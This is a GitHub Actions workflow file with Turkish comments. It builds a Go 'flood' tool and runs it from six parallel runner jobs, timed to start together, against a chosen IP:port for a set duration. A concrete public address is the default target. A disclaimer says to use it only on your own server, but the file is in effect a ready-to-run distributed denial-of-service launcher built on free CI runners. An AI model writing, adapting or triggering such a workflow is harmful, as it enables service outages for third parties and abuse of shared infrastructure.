name: flood-6-node

on:
  workflow_dispatch:
    inputs:
      target:
        description: "Hedef IP:port (SADECE kendi sunucun)"
        required: true
        default: "102.135.110.36:80"
      duration:
        description: "Saniye"
        required: true
        default: "30"

jobs:
  node:
    name: node-${{ matrix.id }}
    runs-on: ubuntu-latest
    timeout-minutes: 10
    strategy:
      fail-fast: false
      matrix:
        id: [1, 2, 3, 4, 5, 6]   # <-- 6 node
    steps:
      - uses: actions/checkout@v4

      - uses: actions/setup-go@v5
        with:
          go-version: "1.22"

      - name: Build
        run: cd flood && go build -o flood .

      - name: Sync start time
        id: sync
        run: |
          # Tüm job'lar aynı epoch'a başlasın (10 sn sonrası)
          START=$(($(date +%s) + 10))
          echo "start=$START" >> "$GITHUB_OUTPUT"
          echo "node ${{ matrix.id }} başlangıç: $START"

      - name: Flood
        run: |
          cd flood
          WAIT=$(( ${{ steps.sync.outputs.start }} - $(date +%s) ))
          [ "$WAIT" -gt 0 ] && sleep "$WAIT"
          ./flood -target "${{ inputs.target }}" -dur "${{ inputs.duration }}s" \
                  -workers 8 -size 64 | tee result-${{ matrix.id }}.txt

      - name: Upload result
        uses: actions/upload-artifact@v4
        with:
          name: result-node-${{ matrix.id }}
          path: flood/result-${{ matrix.id }}.txt
